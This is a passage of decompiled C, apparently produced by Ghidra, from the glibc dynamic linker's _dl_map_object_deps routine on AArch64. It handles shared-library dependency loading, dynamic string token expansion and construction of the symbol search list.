  *(undefined8 *)(puVar11 + lVar25) = 0;
  if (0x3ff < uVar17) {
    *(undefined8 *)(puVar11 + lVar25 + 0x400) = 0;
  }
  piVar34 = (int *)(puVar11 + lVar25 + 0x10);
  *piVar34 = 0;
  *(long **)(puVar11 + lVar25 + 0x18) = param_1;
  *(undefined1 **)(puVar11 + lVar25 + 0x20) = puVar11 + lVar25 + 0x28;
  *(ushort *)((long)param_1 + 0x364) =
       *(ushort *)((long)param_1 + 0x364) & 0xff00 |
       *(ushort *)((long)param_1 + 0x364) & 0x3f | 0x40;
  if (param_3 == 0) {
    iVar15 = 1;
    plVar39 = param_1;
    local_470 = piVar34;
  }
  else {
    uVar17 = 0;
    puVar31 = (undefined4 *)(puVar11 + lVar25 + 0x28);
    do {
      iVar15 = (int)uVar17;
      *puVar31 = 0;
      lVar32 = *(long *)(param_2 + uVar17 * 8);
      uVar17 = uVar17 + 1;
      *(long *)(puVar31 + 2) = lVar32;
      *(int **)(puVar31 + 4) = piVar34 + (ulong)(iVar15 + 2) * 6;
      *(ushort *)(lVar32 + 0x364) =
           *(ushort *)(lVar32 + 0x364) & 0xff00 | *(ushort *)(lVar32 + 0x364) & 0x3f | 0x40;
      puVar31 = puVar31 + 6;
    } while (uVar17 != param_3);
    iVar15 = param_3 + 1;
    plVar39 = *(long **)(puVar11 + lVar25 + 0x18);
    local_470 = piVar34 + (ulong)param_3 * 6;
  }
  puVar10 = PTR_DAT_0051fc88;
  local_470[4] = 0;
  local_470[5] = 0;
  local_408 = 0x400;
  lVar32 = tpidr_el0;
  puVar41 = (undefined1 *)plVar39[0x61];
  iVar4 = *(int *)(lVar32 + 0x50);
  *(undefined4 *)(lVar32 + 0x50) = 0;
  puVar9 = PTR_DAT_0051fbc0;
  puVar8 = PTR_DAT_0051fba0;
  *piVar34 = 1;
  puVar13 = puVar11 + lVar25;
  local_488 = piVar34;
  local_410 = local_400;
  if (puVar41 == (undefined1 *)0x0) goto LAB_004a4814;
  do {
    puVar41 = (undefined1 *)0x0;
LAB_004a4774:
    if (((plVar39[9] != 0) || (plVar39[0x46] != 0)) || (uVar40 = 0, plVar39[0x44] != 0)) {
      local_460 = *(long *)(plVar39[0xd] + 8);
      if ((*(byte *)((long)plVar39 + 0x366) >> 5 & 1) != 0) {
        local_460 = local_460 + *plVar39;
      }
      puVar35 = (ulong *)plVar39[2];
      local_428 = local_460;
      uVar17 = *puVar35;
      local_438 = plVar39;
      local_430 = param_4;
      local_42c = param_5;
      if (uVar17 == 0) {
        uVar40 = 0;
      }
      else {
        uVar43 = 0;
        puVar18 = puVar14;
        piVar6 = local_488;
        do {
          local_498 = piVar6;
          if (uVar17 == 1) {
            pcVar29 = (char *)(local_460 + puVar35[1]);
            lVar25 = FUN_0044f4a0(pcVar29);
            pcVar20 = pcVar29;
            if (lVar25 != 0) {
              if (*(int *)puVar10 != 0) {
LAB_004a51a8:
                FUN_00482c20(0,pcVar29,0,"DST not allowed in SUID/SGID programs");
              }
              lVar19 = thunk_FUN_00400290(pcVar29);
              if (plVar39[0x72] == 0) {
                if (*(char *)plVar39[1] != '\0') {
                  uVar30 = 0xe4;
LAB_004a51cc:
                  FUN_00460a80("(l)->l_name[0] == \'\\0\' || is_rtld_link_map (l)","dl-deps.c",
                               uVar30,"_dl_map_object_deps");
                }
                lVar23 = FUN_00452760();
                plVar39[0x72] = lVar23;
                if (0xfffffffffffffffd < lVar23 - 1U) goto LAB_004a4b44;
LAB_004a4908:
                uVar17 = thunk_FUN_00400290();
              }
              else {
                if (plVar39[0x72] != -1) goto LAB_004a4908;
LAB_004a4b44:
                uVar17 = 0;
              }
              uVar36 = *(ulong *)puVar8;
              if (uVar36 < 0x15) {
                uVar36 = 0x15;
              }
              if (uVar36 < uVar17) {
                uVar36 = uVar17;
              }
              uVar17 = lVar19 + (uVar36 - 4) * lVar25 + 0xf;
              for (puVar13 = (undefined1 *)puVar18;
                  puVar13 != (undefined1 *)((long)puVar18 + -(uVar17 & 0xffffffffffff0000));
                  puVar13 = puVar13 + -0x10000) {
                *(undefined8 *)(puVar13 + -0xfc00) = 0;
              }
              uVar17 = uVar17 & 0xfff0;
              lVar25 = -uVar17;
              puVar18 = (undefined8 *)(puVar13 + lVar25);
              *(undefined8 *)(puVar13 + lVar25) = 0;
              if (0x3ff < uVar17) {
                *(undefined8 *)(puVar13 + lVar25 + 0x400) = 0;
              }
              pcVar20 = (char *)FUN_0044f580(plVar39,pcVar29,puVar13 + lVar25 + 0x10);
              if (*pcVar20 == '\0') {
                puVar14 = (undefined8 *)(puVar13 + lVar25);
                if ((*(uint *)puVar9 & 1) != 0) {
                  FUN_004531c8("cannot load auxiliary `%s\' because of empty dynamic string token substitution\n"
                               ,pcVar29);
                  puVar14 = (undefined8 *)(puVar13 + lVar25);
                }
                goto LAB_004a4a00;
              }
            }
            local_420 = pcVar20;
            iVar16 = FUN_00482c90(auStack_450,FUN_004a45c0,&local_438);
            if (local_448 != 0) {
LAB_004a4b74:
              if (iVar16 == 0) {
                iVar16 = -1;
              }
              goto LAB_004a4b7c;
            }
            puVar14 = puVar18;
            if ((*(ushort *)(local_418 + 0x364) & 0xc0) == 0) {
              puVar14 = puVar18 + -4;
              puVar18[-3] = 0;
              puVar18[-1] = local_418;
              *puVar18 = 0;
              *(undefined4 *)(puVar18 + -2) = 0;
              *(undefined8 **)(local_470 + 4) = puVar18 + -2;
              iVar15 = iVar15 + 1;
              *(ushort *)(local_418 + 0x364) =
                   *(ushort *)(local_418 + 0x364) & 0xff00 |
                   *(ushort *)(local_418 + 0x364) & 0x3f | 0x40;
              local_470 = (int *)(puVar18 + -2);
            }
            if (puVar41 != (undefined1 *)0x0) {
              *(long *)(puVar41 + uVar43 * 8) = local_418;
              uVar43 = (ulong)((int)uVar43 + 1);
            }
          }
          else {
            puVar14 = puVar18;
            if ((uVar17 & 0xfffffffffffffffd) == 0x7ffffffd) {
              pcVar29 = (char *)(local_460 + puVar35[1]);
              lVar25 = FUN_0044f4a0(pcVar29);
              pcVar20 = pcVar29;
              if (lVar25 != 0) {
                if (*(int *)PTR_DAT_0051fc88 != 0) goto LAB_004a51a8;
                lVar19 = thunk_FUN_00400290(pcVar29);
                if (plVar39[0x72] == 0) {
                  if (*(char *)plVar39[1] != '\0') {
                    uVar30 = 0x10f;
                    goto LAB_004a51cc;
                  }
                  lVar23 = FUN_00452760();
                  plVar39[0x72] = lVar23;
                  if (0xfffffffffffffffd < lVar23 - 1U) goto LAB_004a5050;
LAB_004a4a6c:
                  uVar17 = thunk_FUN_00400290();
                }
                else {
                  if (plVar39[0x72] != -1) goto LAB_004a4a6c;
LAB_004a5050:
                  uVar17 = 0;
                }
                uVar36 = *(ulong *)PTR_DAT_0051fba0;
                if (uVar36 < 0x15) {
                  uVar36 = 0x15;
                }
                if (uVar36 < uVar17) {
                  uVar36 = uVar17;
                }
                uVar17 = lVar19 + (uVar36 - 4) * lVar25 + 0xf;
                for (puVar13 = (undefined1 *)puVar18;
                    puVar13 != (undefined1 *)((long)puVar18 + -(uVar17 & 0xffffffffffff0000));
                    puVar13 = puVar13 + -0x10000) {
                  *(undefined8 *)(puVar13 + -0xfc00) = 0;
                }
                uVar17 = uVar17 & 0xfff0;
                lVar25 = -uVar17;
                puVar18 = (undefined8 *)(puVar13 + lVar25);
                *(undefined8 *)(puVar13 + lVar25) = 0;
                if (0x3ff < uVar17) {
                  *(undefined8 *)(puVar13 + lVar25 + 0x400) = 0;
                }
                pcVar20 = (char *)FUN_0044f580(plVar39,pcVar29,puVar13 + lVar25 + 0x10);
                if (*pcVar20 == '\0') {
                  if (*puVar35 == 0x7ffffffd) {
                    FUN_00482c20(0,pcVar29,0,"empty dynamic string token substitution");
                  }
                  puVar14 = (undefined8 *)(puVar13 + lVar25);
                  if ((*(uint *)PTR_DAT_0051fbc0 & 1) != 0) {
                    FUN_004531c8("cannot load auxiliary `%s\' because of empty dynamic string token substitution\n"
                                 ,pcVar29);
                    puVar14 = (undefined8 *)(puVar13 + lVar25);
                  }
                  goto LAB_004a4a00;
                }
              }
              local_420 = pcVar20;
              if ((*(uint *)PTR_DAT_0051fbc0 & 1) != 0) {
                pcVar29 = (char *)plVar39[1];
                if (*(char *)plVar39[1] == '\0') {
                  pcVar29 = "<main program>";
                  if ((char *)**(undefined8 **)PTR_PTR_0051fd08 != (char *)0x0) {
                    pcVar29 = (char *)**(undefined8 **)PTR_PTR_0051fd08;
                  }
                }
                FUN_004531c8("load auxiliary object=%s requested by file=%s\n",pcVar20,pcVar29);
              }
              iVar16 = FUN_00482c90(auStack_450,FUN_004a45c0,&local_438);
              if (local_448 == 0) {
                puVar14 = puVar18 + -4;
                puVar18[-3] = 0;
                local_498 = (int *)(puVar18 + -2);
                uVar30 = *(undefined8 *)(piVar6 + 2);
                uVar22 = *(undefined8 *)(piVar6 + 4);
                *(undefined8 *)local_498 = *(undefined8 *)piVar6;
                puVar18[-1] = uVar30;
                *puVar18 = uVar22;
                *piVar6 = 0;
                *(long *)(piVar6 + 2) = local_418;
                if (puVar41 != (undefined1 *)0x0) {
                  *(long *)(puVar41 + uVar43 * 8) = local_418;
                  uVar43 = (ulong)((int)uVar43 + 1);
                }
                piVar27 = local_498;
                piVar7 = local_470;
                if ((*(ushort *)(local_418 + 0x364) & 0xc0) == 0) {
                  *(int **)(piVar6 + 4) = local_498;
                  iVar15 = iVar15 + 1;
                  *(ushort *)(local_418 + 0x364) =
                       *(ushort *)(local_418 + 0x364) & 0xff00 |
                       *(ushort *)(local_418 + 0x364) & 0x3f | 0x40;
                  lVar25 = *(long *)(local_418 + 0x20);
                }
                else {
                  do {
                    piVar26 = piVar27;
                    piVar27 = *(int **)(piVar26 + 4);
                    if (piVar27 == (int *)0x0) {
                      uVar30 = puVar18[-1];
                      uVar22 = *puVar18;
                      *(undefined8 *)piVar6 = *(undefined8 *)local_498;
                      *(undefined8 *)(piVar6 + 2) = uVar30;
                      *(undefined8 *)(piVar6 + 4) = uVar22;
                      puVar14 = puVar18 + -4;
                      local_498 = piVar6;
                      goto LAB_004a4a00;
                    }
                  } while (*(long *)(piVar27 + 2) != local_418);
                  *(int **)(piVar6 + 4) = local_498;
                  piVar27 = *(int **)(piVar26 + 4);
                  *(undefined8 *)(piVar26 + 4) = *(undefined8 *)(piVar27 + 4);
                  lVar25 = *(long *)(local_418 + 0x20);
                  if (piVar27 == local_470) {
                    piVar7 = piVar26;
                  }
                }
                if (lVar25 != 0) {
                  *(undefined8 *)(lVar25 + 0x18) = *(undefined8 *)(local_418 + 0x18);
                }
                if (*(long *)(local_418 + 0x18) != 0) {
                  *(long *)(*(long *)(local_418 + 0x18) + 0x20) = lVar25;
                }
                lVar25 = puVar18[-1];
                *(undefined8 *)(local_418 + 0x20) = *(undefined8 *)(lVar25 + 0x20);
                *(long *)(lVar25 + 0x20) = local_418;
                if (*(long *)(local_418 + 0x20) != 0) {
                  *(long *)(*(long *)(local_418 + 0x20) + 0x18) = local_418;
                }
                *(long *)(local_418 + 0x18) = lVar25;
                local_470 = local_498;
                if (piVar7 != piVar6) {
                  puVar14 = puVar18 + -4;
                  local_470 = piVar7;
                }
              }
              else {
                if (*puVar35 != 0x7ffffffd) goto LAB_004a4b74;
                FUN_004832c0(auStack_450);
                puVar14 = puVar18;
              }
            }
          }
LAB_004a4a00:
          uVar40 = (uint)uVar43;
          puVar35 = puVar35 + 2;
          uVar17 = *puVar35;
          puVar18 = puVar14;
          piVar6 = local_498;
        } while (uVar17 != 0);
      }
    }
    if (puVar41 != (undefined1 *)0x0) {
      uVar42 = uVar40 + 1;
      *(undefined8 *)(puVar41 + (ulong)uVar40 * 8) = 0;
      puVar18 = (undefined8 *)FUN_00439ba0((ulong)(uVar42 * 2 + 1) << 3);
      if (puVar18 == (undefined8 *)0x0) {
        if (local_410 != local_400) {
          FUN_0043a32c();
        }
        FUN_00482c20(0xc,param_1[1],0,"cannot allocate dependency list");
      }
      *puVar18 = plVar39;
      thunk_FUN_00400290(puVar18 + 1,puVar41,(ulong)uVar42 << 3);
      thunk_FUN_00400290(puVar18 + (uVar40 + 2),puVar18,(ulong)uVar42 << 3);
      DataMemoryBarrier(2,3);
      plVar39[0x81] = (long)puVar18;
      *(byte *)((long)plVar39 + 0x366) = *(byte *)((long)plVar39 + 0x366) | 0x10;
    }
    if (*local_488 != 0) {
      while (local_488 = *(int **)(local_488 + 4), local_488 != (int *)0x0) {
        if (*local_488 == 0) goto LAB_004a47f8;
      }
      iVar16 = 0;
LAB_004a4b7c:
      if (local_410 != local_400) {
        FUN_0043a32c();
      }
      if (*(int *)(lVar32 + 0x50) == 0 && iVar4 != 0) {
        *(int *)(lVar32 + 0x50) = iVar4;
      }
      local_470 = (int *)param_1[0x81];
      if (local_470 != (int *)0x0) {
        if ((*(ushort *)((long)param_1 + 0x364) & 3) == 2) {
          if (param_1[0x61] != 0) {
            FUN_00460a80("map->l_searchlist.r_list == NULL","dl-deps.c",0x1c8,"_dl_map_object_deps")
            ;
          }
        }
        else {
          local_470 = (int *)0x0;
        }
      }
      plVar39 = (long *)FUN_00439ba0((ulong)(iVar15 * 2 + 1) << 3);
      if (plVar39 == (long *)0x0) goto LAB_004a5250;
      uVar17 = 0;
      uVar43 = 0xffffffff;
      *(int *)(param_1 + 0x62) = iVar15;
      plVar3 = plVar39 + (iVar15 + 1);
      param_1[0x61] = (long)plVar3;
      goto LAB_004a4c08;
    }
LAB_004a47f8:
    plVar39 = *(long **)(local_488 + 2);
    puVar41 = (undefined1 *)plVar39[0x61];
    *local_488 = 1;
    puVar13 = (undefined1 *)puVar14;
  } while (puVar41 != (undefined1 *)0x0);
LAB_004a4814:
  puVar14 = (undefined8 *)puVar13;
  if (((plVar39[0x81] == 0 && param_1 != plVar39) && (*(short *)((long)plVar39 + 0x302) != 0)) &&
     (uVar17 = FUN_0043bae0(&local_410,*(short *)((long)plVar39 + 0x302),8), puVar41 = local_410,
     (uVar17 & 1) == 0)) {
    FUN_00482c20(0xc,param_1[1],0,"cannot allocate dependency buffer");
  }
  goto LAB_004a4774;
LAB_004a4c08:
  do {
    plVar24 = *(long **)(piVar34 + 2);
    if ((param_4 != 0) && ((*(ushort *)((long)plVar24 + 0x364) >> 0xe & 1) != 0)) {
      while( true ) {
        *(int *)(param_1 + 0x62) = (int)param_1[0x62] + -1;
        *(ushort *)((long)plVar24 + 0x364) = *(ushort *)((long)plVar24 + 0x364) & 0xff3f;
        piVar34 = *(int **)(piVar34 + 4);
        if (piVar34 == (int *)0x0) break;
        plVar24 = *(long **)(piVar34 + 2);
        if ((*(ushort *)((long)plVar24 + 0x364) >> 0xe & 1) == 0) goto LAB_004a4c14;
      }
      break;
    }
LAB_004a4c14:
    plVar3[uVar17] = (long)plVar24;
    uVar40 = (uint)uVar43;
    if (param_1 == plVar24) {
      uVar40 = (uint)uVar17;
    }
    uVar43 = (ulong)uVar40;
    uVar17 = (ulong)((uint)uVar17 + 1);
    *(ushort *)((long)plVar24 + 0x364) = *(ushort *)((long)plVar24 + 0x364) & 0xff3f;
    piVar34 = *(int **)(piVar34 + 4);
  } while (piVar34 != (int *)0x0);
  puVar33 = (uint *)param_1[0x82];
  uVar40 = (uint)uVar17;
  if (puVar33 == (uint *)0x0) {
    piVar34 = (int *)0x0;
  }
  else {
    if (uVar40 == 0) {
      *(ushort *)((long)param_1 + 0x364) = *(ushort *)((long)param_1 + 0x364) & 0xff3f;
      uVar42 = *puVar33;
      if (uVar42 == 0) goto LAB_004a50c0;
LAB_004a4c7c:
      puVar2 = puVar33 + 2;
      piVar34 = (int *)0x0;
      uVar36 = 0;
      do {
        while (iVar15 = (int)uVar36,
              (*(ushort *)(*(long *)(puVar2 + uVar36 * 2) + 0x364) & 0xc0) != 0) {
          piVar34 = (int *)FUN_00439ba0(((ulong)*(uint *)(param_1 + 0x83) + 1) * 8);
          if (piVar34 != (int *)0x0) {
            thunk_FUN_00400290(piVar34 + 2,puVar2,uVar36 << 3);
            uVar42 = *puVar33;
            if (iVar15 + 1U < uVar42) {
              puVar28 = puVar2 + uVar36 * 2;
              uVar37 = uVar36;
              do {
                uVar38 = uVar37;
                if ((*(ushort *)(*(long *)(puVar28 + 2) + 0x364) & 0xc0) == 0) {
                  uVar38 = (ulong)((int)uVar37 + 1);
                  *(long *)(piVar34 + uVar37 * 2 + 2) = *(long *)(puVar28 + 2);
                }
                puVar28 = puVar28 + 2;
                uVar37 = uVar38;
              } while (puVar33 + (((uVar42 - 2) - iVar15) + uVar36) * 2 + 4 != puVar28);
              *piVar34 = (int)uVar38;
              uVar36 = (ulong)uVar42;
            }
            else {
              uVar36 = (ulong)(iVar15 + 1U);
              *piVar34 = iVar15;
            }
          }
          uVar42 = *puVar33;
          uVar1 = (int)uVar36 + 1;
          uVar36 = (ulong)uVar1;
          if (uVar42 <= uVar1) goto LAB_004a4d60;
        }
        uVar36 = (ulong)(iVar15 + 1U);
      } while (iVar15 + 1U < uVar42);
LAB_004a4d60:
      plVar24 = plVar3;
      if (uVar40 == 0) goto LAB_004a50c0;
    }
    else {
      plVar24 = plVar3;
      do {
        plVar21 = plVar24 + 1;
        uVar5 = *(ushort *)(*plVar24 + 0x364);
        *(ushort *)(*plVar24 + 0x364) = uVar5 & 0xff00 | uVar5 & 0x3f | 0x40;
        plVar24 = plVar21;
      } while (plVar21 != plVar3 + uVar17);
      *(ushort *)((long)param_1 + 0x364) = *(ushort *)((long)param_1 + 0x364) & 0xff3f;
      uVar42 = *puVar33;
      if (uVar42 != 0) goto LAB_004a4c7c;
      piVar34 = (int *)0x0;
      plVar24 = plVar3;
    }
    do {
      plVar21 = plVar24 + 1;
      *(ushort *)(*plVar24 + 0x364) = *(ushort *)(*plVar24 + 0x364) & 0xff3f;
      plVar24 = plVar21;
    } while (plVar21 != plVar3 + uVar17);
  }
  uVar42 = (uint)uVar43;
  if (uVar42 < uVar40) {
    if (uVar42 == 0) {
      thunk_FUN_00400290(plVar39,plVar3,uVar17 * 8);
    }
    else {
      lVar25 = 0;
      *plVar39 = plVar3[uVar43];
      do {
        *(undefined8 *)((long)plVar39 + lVar25 + 8) = *(undefined8 *)((long)plVar3 + lVar25);
        lVar25 = lVar25 + 8;
      } while (uVar43 * 8 != lVar25);
      uVar1 = uVar42 + 1;
      if (uVar1 < uVar40) {
        lVar25 = 0;
        do {
          plVar39[(ulong)uVar1 + lVar25] = plVar3[(ulong)uVar1 + lVar25];
          lVar25 = lVar25 + 1;
        } while ((ulong)((uVar40 - 2) - uVar42) + 1 != lVar25);
      }
    }
    FUN_00495808(plVar39,uVar17,
                 *(long *)(PTR_PTR_0051ffe0 + *(long *)(*plVar39 + 0x30) * 0x78 + 0x20) != *plVar39,
                 0);
    plVar39[uVar17] = 0;
    DataMemoryBarrier(2,3);
    param_1[0x81] = (long)plVar39;
    *(byte *)((long)param_1 + 0x366) = *(byte *)((long)param_1 + 0x366) | 0x10;
    if (piVar34 != (int *)0x0) {
      DataMemoryBarrier(2,3);
      lVar25 = param_1[0x82];
      param_1[0x82] = (long)piVar34;
      FUN_00486520(lVar25);
    }
    if (local_470 != (int *)0x0) {
      FUN_00486520();
    }
    if (iVar16 == 0) {
      return;
    }
    if (iVar16 == -1) {
      iVar16 = 0;
    }
    FUN_00482bcc(iVar16,auStack_450,0);
LAB_004a5250:
    FUN_00482c20(0xc,param_1[1],0,"cannot allocate symbol search list");
  }
LAB_004a50c0:
  FUN_00460a80("map_index < nlist","dl-deps.c",0x214,"_dl_map_object_deps");
}
